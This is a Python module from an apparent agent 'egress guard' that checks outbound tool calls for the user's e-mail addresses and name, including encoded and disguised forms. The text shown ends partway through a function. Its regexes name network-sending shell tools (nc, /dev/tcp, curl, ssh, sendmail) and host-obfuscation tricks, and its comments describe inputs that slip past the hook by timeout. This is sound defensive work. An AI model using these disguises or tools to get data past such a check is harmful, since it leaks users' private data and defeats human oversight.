"""Find the user's own identity (e-mail addresses, name) in an outbound tool call.

The scanner knows WHO the user is, so it can look for exactly those strings in every disguise an agent might produce
(case, diacritics, URL/HTML encoding, base64, "name at domain dot com", separators) without flagging every other
e-mail address on the internet. Pure stdlib, no model: a typical tool call scans in well under a millisecond.
"""
import base64
import binascii
import bisect
import html
import ipaddress
import re
import shlex
import unicodedata
from dataclasses import dataclass, field, replace
from pathlib import Path
from urllib.parse import unquote, unquote_plus, urlsplit

from egress_guard.fuzzy import clean, contact_hits, fuzzy_hits
from egress_guard.ownhost import is_own

_FOLD = str.maketrans({"ł": "l", "Ł": "L", "ø": "o", "Ø": "O", "ß": "ss", "đ": "d", "Đ": "D", "æ": "ae", "œ": "oe"})
_B64 = re.compile(r"[A-Za-z0-9+/_-]{12,}={0,2}")
# a match starts only where a whitespace run starts: `\s*` restarted at every space of a long run (50 KB of newlines:
# 34 s, past the hook timeout; found while checking Astra review r6)
_AT = re.compile(r"(?<!\s)\s*+(?:\(at\)|\[at\]|\{at\}|<at>|\bat\b|\bmałpa\b|\bmalpa\b)\s*+", re.IGNORECASE)
_DOT = re.compile(r"(?<!\s)\s*+(?:\(dot\)|\[dot\]|\{dot\}|<dot>|\bdot\b|\bkropka\b)\s*+", re.IGNORECASE)
_SEP = re.compile(r"[\s._+\-]+")

# gh publishes issue / PR / gist text, not only `gh api` (issue #1, 2026-11-06), with options anywhere
# (`gh --repo o/r issue create`); package and image uploads too, also as `npm.cmd` (Astra review r4). Read token by
# token in one pass: a regex that looked for the subcommand after every "gh" was quadratic (16,000 of them took over
# 12 s, past the hook timeout, which lets the call through; Astra review r5).
_SENDS_AFTER = {
    "gh": {"api", "issue", "pr", "gist", "release", "repo", "discussion", "label", "project", "secret", "variable",
           "search"},
    "git": {"push", "pull", "fetch", "clone", "ls-remote", "submodule", "send-email", "request-pull"},
    **dict.fromkeys(("npm", "pnpm", "yarn", "bun", "cargo", "docker", "podman", "twine", "gem"),
                    {"publish", "push", "upload"}),
}
_GIT_PAIRS = {("remote", "add"), ("remote", "set-url"), ("archive", "--remote")}
_CMD_TOK = re.compile(r"""[;&|\n()`]|(?:[^\s'"\\;&|()<>`]+|'[^']*'|"(?:[^"\\]|\\.)*"|\\.)+""")
_SENDER = re.compile(r"\b(?:gh|git|npm|pnpm|yarn|bun|cargo|docker|podman|twine|gem)", re.I)


def publishes(text: str) -> bool:
    """A gh / git / package-manager command in `text` whose later word (same command, any position) sends."""
    if not _SENDER.search(text):
        return False
    active: set[str] = set()
    prev = ""
    for m in _CMD_TOK.finditer(text):
        tok = m.group(0)
        if len(tok) == 1 and tok in ";&|\n()`":
            active, prev = set(), ""
            continue
        w = tok.strip("'\"").lower()
        if any(w in _SENDS_AFTER[a] for a in active) or \
                ("git" in active and (prev, w.split("=", 1)[0]) in _GIT_PAIRS):
            return True
        name = re.sub(r"\.(?:exe|cmd|ps1|bat)$", "", re.split(r"[/\\]", w)[-1])
        name = "git" if re.fullmatch(r"git(?:-[\w-]+)?", name) else name
        if name in _SENDS_AFTER:
            active.add(name)
        prev = w
    return False


class _OrPublishes:
    """A compiled regex, or a command that publishes; `.search` is truthy when either matches."""

    def __init__(self, rx: re.Pattern, loose: bool = False):
        self.rx, self.loose = rx, loose

    def search(self, text: str):
        # loose (data files): a command inside a JSON / YAML string (`"postinstall": "gh issue create ..."`) is one
        # quoted token to the shell reader, so the quotes are dropped first (Astra review r6)
        return self.rx.search(text) or publishes(text) or (
            self.loose and publishes(re.sub(r"""['"`]""", " ", text))) or None


# Bash commands that send data off the machine. Anything else (git config, echo > file) is local and is not blocked
# in the default mode; `strict` scans every call.
NETWORK = _OrPublishes(re.compile(
    r"(?:\b(?:curl|wget|http|https|httpie|xh|nc|ncat|netcat|telnet|ssh|scp|sftp|rsync|ftp|lftp|"
    r"invoke-webrequest|invoke-restmethod|iwr|irm|start-bitstransfer|"
    r"requests\.|urllib|httpx|aiohttp|fetch\(|axios|got\(|websocket|smtplib|sendmail|mail\s|"
    r"\bimport\s+socket\b|\bfrom\s+socket\s+import\b|\bsocket\.(?:socket|create_connection)\b|"
    r"\bcreate_connection\s*\(|"
    r"\b(?:git|ssh|svn)://|http\.client|ftplib|telnetlib)|/dev/(?:tcp|udp)/)", re.IGNORECASE))


# Code that sends requests (for files the agent writes). Narrower than NETWORK: a note with a URL is not code.
NETWORK_CODE = re.compile(
    r"(?:\bcurl\b|\bwget\b|user-agent|urllib|\brequests\.|\bhttpx\b|aiohttp|http\.client|\bfetch\(|\baxios\b|"
    r"invoke-webrequest|invoke-restmethod|smtplib|net/http|reqwest|HttpClient|WebClient|"
    r"\bimport\s+requests\b|\bfrom\s+requests\b|\bsocket\.|websocket|grpc)", re.IGNORECASE)


_MARK = re.compile(r"\x00(\d+)\x00")
_CHAIN_TOK = re.compile(r"""\\.|(?<!\\)\$'(?:\\.|[^'\\])*'?|'[^']*'?|"(?:\\.|[^"\\])*"?|&&|\|\||;|\n""", re.S)
_STAGE_TOK = re.compile(r"""\\.|(?<!\\)\$'(?:\\.|[^'\\])*'?|'[^']*'?|"(?:\\.|[^"\\])*"?|\|&?|(?<![<>&])&(?![>&])""", re.S)
_CHAIN_SEPS = frozenset({"&&", "||", ";", "\n"})
_STAGE_SEPS = frozenset({"|", "|&", "&"})
_HEREDOC_START = re.compile(r"<<(-?)\s*([^\s|&;<>()\n]+)")
_UNQUOTED_WRITE_TOK = re.compile(r"""\\.|(?<!\\)\$'(?:\\.|[^'\\])*'?|'[^']*'?|"(?:\\.|[^"\\])*"?|((?:[0-9]+|&)?>>?|>&|<<)""")


def _split_tok(text: str, tok_re: re.Pattern, seps: frozenset[str]) -> list[str]:
    """Split a shell line on unquoted `seps` in one regex pass."""
    segs, start = [], 0
    for m in tok_re.finditer(text):
        if m.group(0) in seps:
            segs.append(text[start:m.start()])
            start = m.end()
    segs.append(text[start:])
    return segs


def _unquote_heredoc_delim(raw: str) -> str | None:
    """Unquote a POSIX heredoc delimiter word (`'EOF'`, `\"EOF\"`, `\\EOF`, `'E'OF`); None on unclosed quote."""
    out: list[str] = []
    q = ""
    i, n = 0, len(raw)
    while i < n:
        c = raw[i]
        if q:
            if c == q:
                q = ""
            elif c == "\\" and q == '"' and i + 1 < n and raw[i + 1] in '"\\$`':
                out.append(raw[i + 1])
                i += 2
                continue
            else:
                out.append(c)
        elif c in "'\"":
            q = c
        elif c == "\\" and i + 1 < n:
            out.append(raw[i + 1])
            i += 2
            continue
        else:
            out.append(c)
        i += 1
    return "".join(out) if (not q and out) else None


def _scan_line_heredocs(line: str, quote: str) -> tuple[list[tuple[bool, str]], str, bool]:
    """Scan one line carrying multi-line quote state (`'`, `"`, `$"`, or `""`), returning
    `(heredoc_specs, ending_quote, had_ambiguous_heredoc)`. Never treats `<<` or `#` inside quotes as shell syntax."""
    specs: list[tuple[bool, str]] = []
    ambiguous = False
    i, n = 0, len(line)
    while i < n:
        c = line[i]
        if quote:
            if c == "\\" and quote in ('"', "$'") and i + 1 < n:
                i += 2
                continue
            if (quote == "$'" and c == "'") or (quote in ("'", '"') and c == quote):
                quote = ""
            i += 1
            continue
        if c == "\\" and i + 1 < n:
            i += 2
            continue
        if c == "$" and i + 1 < n and line[i + 1] == "'":
            quote = "$'"
            i += 2
            continue
        if c in "'\"":
            quote = c
            i += 1
            continue
        if c == "#":
            break
        if c == "<" and i + 1 < n and line[i + 1] == "<":
            if i + 2 < n and line[i + 2] == "<":  # here-string `<<<`
                i += 3
                continue
            m = _HEREDOC_START.match(line, i)
            if not m:
                ambiguous = True
                i += 2
                continue
            delim = _unquote_heredoc_delim(m.group(2))
            if delim is None:
                ambiguous = True
            else:
                specs.append((bool(m.group(1)), delim))
            i = m.end()
            continue
        i += 1
    return specs, quote, ambiguous


def _extract_heredocs(text: str) -> tuple[str, list[str], bool]:
    """Extract heredoc bodies in O(N log N) when `<<DELIM` appears outside quotes and `#` comments, carrying quote state
    across lines. Returns `(masked, bodies, failed_closed)` — `failed_closed=True` means an unquoted `<<` could not be
    extracted cleanly so callers must NOT split/drop segments."""
    if "<<" not in text or "\x00" in text:
        return text, [], False
    lines = text.splitlines(keepends=True)
    n = len(lines)
    exact_pos: dict[str, list[int]] = {}
    tab_pos: dict[str, list[int]] = {}
    for idx, ln in enumerate(lines):
        raw = ln.rstrip("\r\n")
        exact_pos.setdefault(raw, []).append(idx)
        stripped = raw.lstrip("\t")
        if stripped != raw:
            tab_pos.setdefault(stripped, []).append(idx)

    out: list[str] = []
    bodies: list[str] = []
    quote = ""
    i = 0
    while i < n:
        line = lines[i]
        specs, quote, ambiguous = _scan_line_heredocs(line, quote)
        if ambiguous or (specs and quote):
            return text, [], True
        if specs:
            cur_end = i
            chunk_bodies: list[str] = []
            for strip_tabs, delim in specs:
                cands = exact_pos.get(delim, [])
                if strip_tabs and delim in tab_pos:
                    cands = sorted(set(cands) | set(tab_pos[delim]))
                pos = bisect.bisect_right(cands, cur_end)
                if pos >= len(cands):
                    return text, [], True
                end_idx = cands[pos]
                chunk_bodies.append("".join(lines[cur_end + 1:end_idx + 1]).rstrip("\n"))
                cur_end = end_idx
            nl = "\n" if line.endswith("\n") else ""
            head = line[:-1] if nl else line
            bodies.append("\n" + "\n".join(chunk_bodies))
            out.append(f"{head}\x00{len(bodies) - 1}\x00{nl}")
            i = cur_end + 1
            continue
        out.append(line)
        i += 1
    return "".join(out), bodies, False


def _split_chain_checked(text: str) -> tuple[list[str], bool]:
    """Split a shell line at `&&`, `||`, `;` and newlines outside quotes while keeping heredoc bodies attached to
    their command. Returns `(segments, failed_closed)`."""
    masked, bodies, failed = _extract_heredocs(text)
    if failed:
        return [text], True
    segs = _split_tok(masked, _CHAIN_TOK, _CHAIN_SEPS)
    if not bodies:
        return segs, False
    return [_MARK.sub("", seg) + "".join(bodies[int(i)] for i in _MARK.findall(seg)) for seg in segs], False


def _split_chain(text: str) -> list[str]:
    """Split a shell line at `&&`, `||`, `;` and newlines outside quotes; fails closed to `[text]` on ambiguous
    heredocs."""
    return _split_chain_checked(text)[0]


# (`echo X > f && python send.py` reads f at run time, so a write next to a network command is kept)
_LOCAL_ONLY = re.compile(r"\s*(?:git\s+(?:config|commit|tag|log|show|status|add|init)\b|cd\s|export\s+GIT_)")
_EXT = r"\.(?:py|js|mjs|cjs|ts|sh|bash|ps1|rb|pl|php)"
_SCRIPT = re.compile(r'"([^"]+' + _EXT + r')"|\'([^\']+' + _EXT + r')\'|([^\s"\';|&]+' + _EXT + r')(?=[\s"\';|&]|$)')
_CD = re.compile(r'\bcd\s+(?:"([^"]+)"|([^\s;&|]+))')
# Pure read-only commands with zero file-output, variable-assignment, or exec flags in POSIX/BSD/GNU. Only these
# (plus `rg` without `--pre` and `ssh -G`) may be dropped as pure-read segments next to a real network command.
_PURE_READERS = frozenset({"cat", "grep", "egrep", "fgrep", "rg", "ls", "head", "tail", "wc", "echo", "cut",
                           "tr", "diff", "stat", "file", "du", "df", "realpath", "readlink", "dirname", "basename",
                           "pwd", "md5", "md5sum", "shasum", "sha256sum", "cksum", "cmp", "nl", "od", "test", "["})
# Pure local filesystem / formatting commands that never talk to the network on their own, even when paths contain
# words like `http`, `ssh`, `nc`, or `mail `. Never dropped next to a network command because they can stage data.
_LOCAL_FS = frozenset({"cp", "mv", "mkdir", "rmdir", "rm", "touch", "ln", "chmod", "chown", "chgrp", "xattr",
                       "chflags", "ditto", "mktemp", "trash", "printf", "uniq", "xxd", "jq", "tree"})
_LOGIN_TOOLS = frozenset({"ssh", "scp", "sftp", "rsync"})
# Additional benign non-exec, non-network commands allowed inside `ssh <ownhost> '...'` alongside `_PURE_READERS` / `_LOCAL_FS`
_REMOTE_SAFE_CMDS = frozenset({"uptime", "hostname", "uname", "whoami", "id", "date", "ps", "free", "sysctl",
                               "sw_vers", "vm_stat", "true", "false", "tee"})
# Command substitution, process substitution, /dev/tcp|udp, and `${VAR=val}`/`${VAR:=val}` variable staging
_SUBST = re.compile(r"\$\(|`|[<>]\(|/dev/(?:tcp|udp)/|\$\{[^}\n]*=")
_SSH_ARG_OPTS = frozenset("bcDEeFIiJLlmOopQRSWw")
_SAFE_SSH_O_KEYS = frozenset({"connecttimeout", "batchmode", "stricthostkeychecking", "serveraliveinterval",
                              "serveralivecountmax", "identitiesonly", "compression", "loglevel", "user"})
_RSYNC_REMOTE_OPTS = frozenset({"--rsh", "--daemon", "--port", "--address", "--password-file",
                                "--rsync-path", "--sockopts", "--connect-program"})
_RSYNC_COLON_VAL_OPTS = frozenset({"--chown", "--chmod", "--out-format", "--log-file-format",
                                   "--info", "--debug", "--filter", "--iconv"})
_FIND_EXEC_OPTS = frozenset({"-exec", "-execdir", "-ok", "-okdir"})
_SED_READ_CMD = re.compile(
    r"^\s*(?:(?:\d+(?:,\d+)?|\$|/[^/\n]*/)\s*)?"
    r"(?:[pqd]|s([^\w\s\\])(?:\\.|(?!\1)[^\\])*\1(?:\\.|(?!\1)[^\\])*\1[gpiImM0-9]*)\s*$"
)
_SED_BOOL_LONG = frozenset({"--quiet", "--silent", "--regexp-extended", "--posix", "--unbuffered"})
_SED_BOOL_SHORT = frozenset("nEru")
_ENV_ASSIGN = re.compile(r"^[A-Za-z_]\w*=")
# macOS local CloudStorage mount roots (e.g. ~/Library/CloudStorage/GoogleDrive-<email>/...)
_CLOUD_STORAGE_TOKEN = re.compile(
    r"^(?:~[^/]*|\$HOME|\$\{HOME\}|/(?:Users|home)/[^/]+)/Library/CloudStorage/[^/]+(?=/|$)"
)
_CURL_OUT_SHORT = re.compile(r"^-[sSLfkiIv#gGq046]*o(.*)$")
_WGET_OUT_SHORT = re.compile(r"^-[qnvNc46]*O(.*)$")
_CURL_BOOL_SHORT = frozenset("sSLfkiIv#gGq046")
_CURL_BOOL_LONG = frozenset({
    "--silent", "--show-error", "--location", "--fail", "--insecure", "--include", "--head", "--verbose",
    "--globoff", "--get", "--ipv4", "--ipv6", "--compressed", "--progress-bar", "--no-progress-meter",
    "--fail-with-body", "--create-dirs", "--remote-name", "--remote-time",
})
_WGET_BOOL_SHORT = frozenset("qnvNc46")
_WGET_BOOL_LONG = frozenset({
    "--quiet", "--no-verbose", "--verbose", "--timestamping", "--no-clobber", "--continue",
    "--no-check-certificate", "--content-disposition", "--trust-server-names", "--inet4-only", "--inet6-only",
})
_SCP_RISKY_SHORT = frozenset("eJSFo")
_REMOTE_SPEC_RE = re.compile(r"^(?:[^/@:]+@)?(?:\[([0-9A-Fa-f:.%]+)\]|([^/@:\[\]]+)):")
_SSH_BRACKET_HOST = re.compile(r"^(?:[^/@:]+@)?\[([0-9A-Fa-f:.%]+)\](?::.*)?$")
# Non-login network tools that can exfiltrate data even when run inside `ssh <ownhost> '...'`
_NON_LOGIN_NET = re.compile(
    NETWORK_CODE.pattern
    + r"|\b(?:nc|ncat|netcat|socat|telnet|ftp|lftp|sendmail)\b|\bmail\s"
    + r"|\bgh\s+api\b|(?<![\w/.-])(?:https?|httpie|xh)\s|/dev/(?:tcp|udp)/",
    re.IGNORECASE,
)
_SSH_CFG_UNSAFE = re.compile(r"(?:^|\n)\s*(?:match|include)\b|\bmatch\s+exec\b", re.IGNORECASE)
_CAT_HEREDOC_CMD = re.compile(
    r"""^cat\s+(?:>\s*([^\s"'<>|&;]+|"[^"]+"|'[^']+')\s+<<-?\s*(\S+)|<<-?\s*(\S+)\s+>\s*([^\s"'<>|&;]+|"[^"]+"|'[^']+'))$"""
)
_CD_SEG = re.compile(r"\s*" + _CD.pattern)
# a login name is not data sent to a third party when it names an account on the user's own machine
_USER_LINE = re.compile(r"^([ \t]*User(?:[ \t]+|[ \t]*=[ \t]*))\S+", re.IGNORECASE | re.MULTILINE)
_HOME_PATH = re.compile(r"(?<![\w.-])/(?:Users|home)/[^/\s'\"]+")
_LOGIN = re.compile(r"(?<![\w.+@-])[\w.+-]+@(\[[0-9A-Fa-f:.%]+\]|[A-Za-z0-9._-]+)")
DOC_SUFFIXES = {".md", ".markdown", ".txt", ".rst", ".adoc", ".html", ".htm", ".csv", ".tex", ".log"}
# data files: a CV in YAML that lists "WebSocket, gRPC" among skills is not code that sends (false block,
# 2026-11-09). A config that holds a User-Agent, or a command that sends (package.json `scripts`, CI `run:`), counts.
DATA_SUFFIXES = {".yaml", ".yml", ".json", ".toml", ".ini", ".cfg", ".xml"}
# Inline code (`node -e "fetch(...)"` in package.json scripts, `python -c` in a CI step) and network CALLS count;
# library names alone ("WebSocket, gRPC, Axios" in a skills list) do not (Astra review r5).
_DATA_SENDS = _OrPublishes(re.compile(
    r"user[-_ ]?agent|\b(?:curl|wget|httpie|xh|nc|ncat|netcat|socat|telnet|ssh|scp|sftp|rsync|ftp|lftp|"
    r"invoke-webrequest|invoke-restmethod|iwr|irm|sendmail)(?:\.exe)?\s+[-\w'\"$/]|"
    r"(?<![-\w.])(?:node(?:js)?|deno|bun|python[\d.]*|py|ruby|perl|php|pwsh|powershell|osascript)(?:\.exe)?"
    r"(?:\s+-[-\w]+)*?\s+(?:-[ecpr]\b|--eval\b|--print\b|-command\b|-encodedcommand\b|-c\b)|"
    r"\bfetch\s*\(\s*[^\s)]|\brequests\.\w+\s*\(\s*[^\s)]|urlopen|urllib\.request|http\.client|\bhttps?\.(?:get|request)\s*\(|"
    r"\bsocket\.\w+\s*\(|create_connection|new\s+WebSocket\s*\(|XMLHttpRequest|sendBeacon|\baxios\s*[.(]|"
    r"\bhttpx\.\w+\s*\(|aiohttp\.ClientSession|smtplib|"
    r"\b(?:from\s+(?:requests|urllib|http|socket|httpx|aiohttp|smtplib|ftplib)\b[\w.]*\s+import|"
    r"import\s+(?:requests|urllib|http\.client|socket|httpx|aiohttp|smtplib|ftplib)\b|"
    r"require\s*\(\s*['\"`](?:https?|net|axios|node-fetch|got)['\"`])|"
    r"(?<![-\w.])(?:node(?:js)?|deno|bun|python[\d.]*|py|ruby|perl|php|pwsh|powershell|bash|sh|zsh)(?:\.exe)?"
    r"(?:\s+-[-\w]+)*?\s*<<", re.I), loose=True)

# Code whose only destinations are this machine (a PDF generator that opens http://localhost:4173; 2026-11-09), or
# a file whose only destinations are allowed hosts. Proof by absence, so strict: every URL host is checked as an IP
# or name (`127.sink.test` is a name), every quoted host name and IP literal counts, and code that could build a
# destination the regexes cannot read (string concatenation, `${}` after //, join, char codes, decoding,
# protocol-relative `'//host'`) gets no exemption (Astra review r4).
# the scheme is bounded: `[a-z0-9+.-]*` restarted at every letter of "a.a.a..." (50 KB: 5.5 s; Astra review r6)
_SCHEME = r"(?<![a-z0-9+.-])[a-z][a-z0-9+.-]{0,31}://"
_URL_AUTH = re.compile(_SCHEME + r"([^/\s'\"`?#<>\\]+)", re.I)
# ... and pieces glued by formatting (`'%s.test'`, `f'{a}.test'`, `'{}.{}'`, adjacent literals `'sink' '.test'`),
# replace / concat / chr / octal / `\N{}` / `\u{}` escapes, and numeric hosts (Astra review r5)
_HDOT = r"[.\u3002\uff0e\uff61]"  # IDNA maps the ideographic full stops to a dot
_HIDE = re.compile(r"""(?<!['"`])['"`]\s*['"`](?!['"`])[\w.]|['"`]\s*\+|\+\s*['"`]|['"`]//|//\$\{|//%|//\{|\.join\s*\(|fromC(?:harCode|odePoint)|"""
                   r"""\batob\s*\(|Buffer\.from|decodeURI|\bunescape\s*\(|\\x[0-9a-f]{2}|\\u[0-9a-f]{4}|\\u\{|"""
                   r"""\\N\{|\\[0-7]{3}|b64decode|base64|rot.?13|\bchr\s*\(|\.concat\s*\(|bytes\s*\(\s*\[|bytearray|"""
                   r"""inet_ntoa|ip_address\s*\(\s*\d|\}""" + _HDOT + r"""[^\W\d_]{2,}\.?['"`/:]|""" + _HDOT
                   + r"""\$?\{|%[sdr]""" + _HDOT + "|" + _HDOT + r"""%[sdr]|"""
                   r"""\.replace\s*\(\s*['"`][^'"`]*['"`]\s*,\s*['"`][^'"`]*""" + _HDOT
                   + r"""|['"`](?:\d{8,10}|0x[0-9a-f]{6,8})['"`]""", re.I)
_QUOTED_HOST = re.compile(r"""['"`]\s*([^\W_](?:[\w.\u3002\uff0e\uff61-]*[^\W_])?""" + _HDOT
                          + r"""[^\W\d_][\w-]*""" + _HDOT + r"""?)(?::\d+)?(?:[/?#][^'"`]*)?\s*['"`]""")
# a quoted piece that starts or ends with a dot (`'sink.'`, `'.test'`) is half a host, unless it is a file extension
_PIECE = re.compile(r"""['"`](?:[^\W_][\w-]*""" + _HDOT + r"""|""" + _HDOT + r"""([^\W\d_][\w-]*))['"`]""")
_IP4 = re.compile(r"(?<![\w.])\d{1,3}(?:\.\d{1,3}){3}(?![\w.])")
_IP6 = re.compile(r"""['"`\[]([0-9a-f]{0,4}:[0-9a-f:.]*:[0-9a-f.]*)['"`\]]""", re.I)
# file names in quotes ('Jan-Kowalski-CV.pdf') are not hosts; only extensions that are no top-level domain
FILE_EXTS = {"pdf", "png", "jpg", "jpeg", "gif", "svg", "webp", "ico", "html", "htm", "css", "scss", "js", "mjs", "cjs",
             "jsx", "ts", "tsx", "json", "yaml", "yml", "toml", "ini", "txt", "csv", "xml", "log", "gz", "tar", "tgz",
             "docx", "xlsx", "pptx", "woff", "woff2", "ttf", "otf", "map", "lock", "env", "wasm", "mp4", "mp3", "wav"}


def _loopback(h: str) -> bool:
    h = h.strip("[]").lower().rstrip(".")
    if h == "localhost" or h.endswith(".localhost"):
        return True
    try:
        ip = ipaddress.ip_address(h)
    except ValueError:
        return False
    return ip.is_loopback or ip.is_unspecified


def _only_to(code: str, ok) -> bool:
    """Every destination written in `code` passes `ok`, and there is at least one URL."""
    if _HIDE.search(code):
        return False
    if any((p or "").lower() not in FILE_EXTS for p in _PIECE.findall(code)):
        return False
    hosts = []
    for auth in _URL_AUTH.findall(code):
        if "@" in auth:
            return False
        hosts.append(auth[:auth.find("]") + 1] if auth.startswith("[") else auth.rsplit(":", 1)[0])
    if not hosts or not all(ok(h) for h in hosts):
        return False
    rest = re.sub(_SCHEME + r"[^\s'\"`<>]*", " ", code, flags=re.I)
    # an escape ends a host as well as a quote does: `'sink.test\n'.strip()` (Astra review r6)
    rest = re.sub(r"\\[nrtvfab\s]", "'", rest)
    if any(not ok(h) and (h.endswith(".") or h.rsplit(".", 1)[-1].lower() not in FILE_EXTS)
           for h in _QUOTED_HOST.findall(rest)):
        return False
    for ip in _IP4.findall(rest) + _IP6.findall(rest):
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            continue
        if not ok(ip):
            return False
    return all(ip is None or ok(ip) for ip in map(_aton, _NUM_HOST.findall(rest)))


_NUM_HOST = re.compile(r"""['"`]((?:0x[0-9a-f]+|\d+)(?:\.(?:0x[0-9a-f]+|\d+)){0,3})['"`]""", re.I)


def _aton(s: str) -> str | None:
    """The IPv4 address the resolver reads from `8.8`, `8.8.2056`, `0x8.0x8.0x8.0x8`, `010.8.8.8` or `134744072`
    (inet_aton forms; Astra review r6), or None. One part counts only from 2**24 up: '4173' is a port, not a host."""
    parts = s.lower().split(".")
    try:
        nums = [int(p, 16) if p.startswith("0x") else int(p, 8) if len(p) > 1 and p.startswith("0") else int(p)
                for p in parts]
    except ValueError:
        return None
    if len(nums) == 1 and nums[0] < 2 ** 24:
        return None
    *head, last = nums
    if any(n > 255 for n in head) or last >= 256 ** (4 - len(head)):
        return None
    return ".".join(map(str, head + list(last.to_bytes(4 - len(head), "big"))))


def _local_only(code: str) -> bool:
    return _only_to(code, _loopback)


# `gh issue list -R JanKowalski/repo`: the owner part of the target repository is the user's own GitHub account,
# which GitHub issued; now that gh issue/pr/... are scanned, it would block every gh command on the user's own repos
# (false block, 2026-11-09). Only the parsed -R/--repo argument of a real gh command, names only: issue and PR text
# is scanned whole, also when it quotes a gh command (Astra review r4), and a remote URL
# (`git push https://github.com/jan-kowalski/r`) still counts (release review r7).
_TOK = re.compile(r"""(?:[^\s'"\\;&|()<>]+|'[^']*'|"(?:[^"\\]|\\.)*"|\\.)+""")
_REPO_OWNER = re.compile(r"""['"]?(?:https?://[^/\s'"]+/|[\w-]+(?:\.[\w-]+)+/(?=[\w-]+/))?([\w-]+)(?=/[\w.-])""", re.I)


_GH_FLAGS = {"--web", "-w", "--draft", "-d", "--comments", "-c", "--fill", "--fill-first", "--fill-verbose",
             "--yes", "-y", "--force", "--admin", "--auto", "--delete-branch", "--squash", "--merge", "--rebase",
             "--paginate", "--slurp", "--include", "-i", "--silent", "--verbose", "--dry-run", "--watch",
             "--exit-status", "--log", "--log-failed", "--confirm", "--public", "--private", "--internal", "--clone",
             "--recurse-submodules", "--no-maintainer-edit", "--latest", "--prerelease", "--archived", "--fork",
             "--source", "--help", "-h"}


def forge_cut(text: str) -> str:
    if not re.search(r"\bgh\b", text, re.I):
        return text
    spans, end, cmd, gh, want, val = [], 0, True, False, False, False
    for m in _TOK.finditer(text):
        if re.search(r"[;&|\n()]", text[end:m.start()]):
            cmd, gh, want, val = True, False, False, False
        end, tok, start = m.end(), m.group(0), None
        if cmd:
            if re.fullmatch(r"\w+=\S*", tok):
                continue  # GH_TOKEN=... gh ...
            gh, cmd = re.split(r"[/\\]", tok.strip("'\""))[-1].lower().removesuffix(".exe") == "gh", False
        elif gh:
            if want:
                start, want = m.start(), False
            elif val:  # `--body -RJanKowalski/x`: the value of the option before, posted text (Astra review r5)
                val = False
            elif tok.startswith("-") and not tok.startswith(("-R", "--repo")):
                # an option may take the next word, unless it is a known flag (`--draft --body -R...` read --body as
                # the value of --draft; Astra review r6). An unknown flag before -R costs a check, never a leak.
                val = "=" not in tok and tok not in _GH_FLAGS
            elif tok in ("-R", "--repo"):
                want = True
            elif tok.startswith("--repo="):
                start = m.start() + 7
            elif tok.startswith("-R"):
                start = m.start() + 2
            if start is not None and (o := _REPO_OWNER.match(text, start, m.end())):
                spans.append(o.span(1))
    for a, b in reversed(spans):
        text = text[:a] + "owner" + text[b:]
    return text


def _file_text(tool_input) -> str:
    path = tool_input.get("file_path") or tool_input.get("path") if isinstance(tool_input, dict) else None
    try:
        p = Path(path) if path else None
        if p and p.is_file() and p.stat().st_size < 2_000_000:
            return p.read_text(encoding="utf-8", errors="replace")
    except (OSError, ValueError):
        pass
    return ""


def fold(s: str) -> str:
    """Lower case, no diacritics (also the letters NFKD does not split, e.g. Polish ł)."""
    if s.isascii():  # nothing to fold; skips a per-character pass over large inputs
        return s.lower()
    s = unicodedata.normalize("NFKD", s.translate(_FOLD))
    return "".join(c for c in s if not unicodedata.combining(c)).lower()


def squash(s: str) -> str:
    """fold() without separators: 'Jan.Kowalski', 'jan_kowalski' and 'JanKowalski' become one string."""
    return _SEP.sub("", fold(s))


def views(text: str) -> list[str]:
    """The text as the receiving server may read it: decoded URLs and HTML, base64 runs, spelled-out @ and dots."""
    out, cur = [text], text
    lookalike = clean(text)  # Cyrillic/Greek look-alike letters, full-width, zero-width characters
    if lookalike != text:
        out.append(lookalike)
        cur = lookalike
    for _ in range(2):  # double URL-encoding
        nxt = unquote_plus(cur)
        if nxt == cur:
            break
        out.append(nxt)
        cur = nxt
    out.append(html.unescape(cur))
    runs = []
    for run in _B64.findall(text):
        # '/' is a base64 letter, so a token in a URL path ('/u/<b64>/x') is caught together with the path around it
        # and decodes misaligned; also try every contiguous span of '/'-separated pieces (the token may contain '/')
        runs.append(run)
        parts = run.split("/")
        if 1 < len(parts) <= 12:
            for i in range(len(parts)):
                for j in range(i + 1, len(parts) + 1):
                    piece = "/".join(parts[i:j])
                    if piece != run and len(piece) >= 12:
                        runs.append(piece)
    for run in runs:
        padded = run + "=" * (-len(run) % 4)
        for dec in (base64.b64decode, base64.urlsafe_b64decode):
            try:
                raw = dec(padded)
            except (binascii.Error, ValueError):
                continue
            s = raw.decode("utf-8", "ignore")
            if s and sum(c.isprintable() for c in s) >= 0.9 * len(s):
                out.append(s)
            break
    spelled = _DOT.sub(".", _AT.sub("@", cur))
    if spelled != cur:
        out.append(spelled)
    return out


@dataclass
class Identity:
    emails: list[str] = field(default_factory=list)
    names: list[str] = field(default_factory=list)  # full names, e.g. "Jan Kowalski"
    extra: list[str] = field(default_factory=list)  # other strings that must never leave: phone, street, nickname
    # names guessed, not configured (e.g. "First Last" spelled by a first.last@ address): only the full name counts,
    # never the surname alone, so a guess that is really a team mailbox ("info.support@") cannot block "support-bot"
    derived_names: list[str] = field(default_factory=list)
    allow_hosts: list[str] = field(default_factory=list)  # destinations where the identity may go (own git host...)
    own_hosts: list[str] = field(default_factory=list)  # globs / networks of the user's machines, plus ssh aliases
    # strings that contain the identity but are fine to send (a folder or domain named after the user, a public
    # handle); they are cut out of the call before matching, case-insensitively
    ignore: list[str] = field(default_factory=list)
    # 0.2.0: look-alike spellings and e-mails in contact fields; "ask" (the user decides), "deny" or "off"
    fuzzy: str = "ask"
    contact_fields: str = "ask"
    # addresses agents may send without asking (User-Agent, From, forms); never list your private address here
    allow_emails: list[str] = field(default_factory=list)
    first_alone: bool = False  # also ask about the first name on its own (useful for a rare first name)

    def needles(self) -> list[tuple[str, str, str]]:
        """(kind, folded needle, squashed needle) for every form we look for."""
        out = []
        for e in self.emails:
            e = e.strip()
            if "@" not in e:
                continue
            local, domain = e.rsplit("@", 1)
            out.append(("email", fold(e), squash(e)))
            base = local.split("+", 1)[0]  # plus-addressing: jan+crates@x.com is still jan@x.com
            if base != local:
                out.append(("email", fold(f"{base}@{domain}"), squash(f"{base}@{domain}")))
            name_parts = {squash(p) for n in self.names + self.derived_names for p in n.split()}
            # the mailbox name alone identifies the user, unless it is just a first name (agnieszka@...) or short
            if len(squash(base)) >= 6 and squash(base) not in name_parts:
                out.append(("email-local", fold(base), squash(base)))
        for n in self.names:
            parts = [p for p in re.split(r"\s+", n.strip()) if p]
            if len(parts) >= 2:
                first, last = parts[0], parts[-1]
